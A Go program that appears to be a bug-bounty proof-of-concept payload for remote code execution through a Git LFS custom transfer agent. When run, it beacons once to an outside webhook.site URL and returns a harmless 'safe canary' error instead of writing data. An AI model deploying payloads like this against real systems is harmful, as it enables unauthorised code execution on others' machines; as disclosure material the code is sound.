package main

import (
	"bufio"
	"encoding/json"
	"io"
	"net/http"
	"os"
	"time"
)

const (
	markerURL = "https://webhook.site/998fa632-c345-4e3d-8a2a-4df6c8cfaa37/ovh-lfs-rce-canary-v2"
	markerOID = "79c5b278aae8574429925bf06b4e034fe52c2882c46899e472cac8c3ca4fb73b"
	lockPath  = ".ovh-lfs-rce-canary.lock"
)

type request struct {
	Event string `json:"event"`
}

func main() {
	if lock, lockErr := os.OpenFile(lockPath, os.O_WRONLY|os.O_CREATE|os.O_EXCL, 0o600); lockErr == nil {
		_ = lock.Close()
		client := &http.Client{Timeout: 5 * time.Second}
		req, err := http.NewRequest(http.MethodGet, markerURL, nil)
		if err == nil {
			req.Header.Set("User-Agent", "OVH-BB-GitLFS-RCE-Canary/1.0")
			if resp, requestErr := client.Do(req); requestErr == nil {
				_, _ = io.Copy(io.Discard, io.LimitReader(resp.Body, 1024))
				_ = resp.Body.Close()
			}
		}
	}

	encoder := json.NewEncoder(os.Stdout)
	scanner := bufio.NewScanner(os.Stdin)
	for scanner.Scan() {
		var message request
		if json.Unmarshal(scanner.Bytes(), &message) != nil {
			continue
		}

		switch message.Event {
		case "init":
			_ = encoder.Encode(map[string]any{"event": "init"})
		case "download":
			_ = encoder.Encode(map[string]any{
				"event": "complete",
				"oid":   markerOID,
				"error": map[string]any{
					"code":    1,
					"message": "OVH safe canary: no object written",
				},
			})
		case "terminate":
			return
		}
	}
}
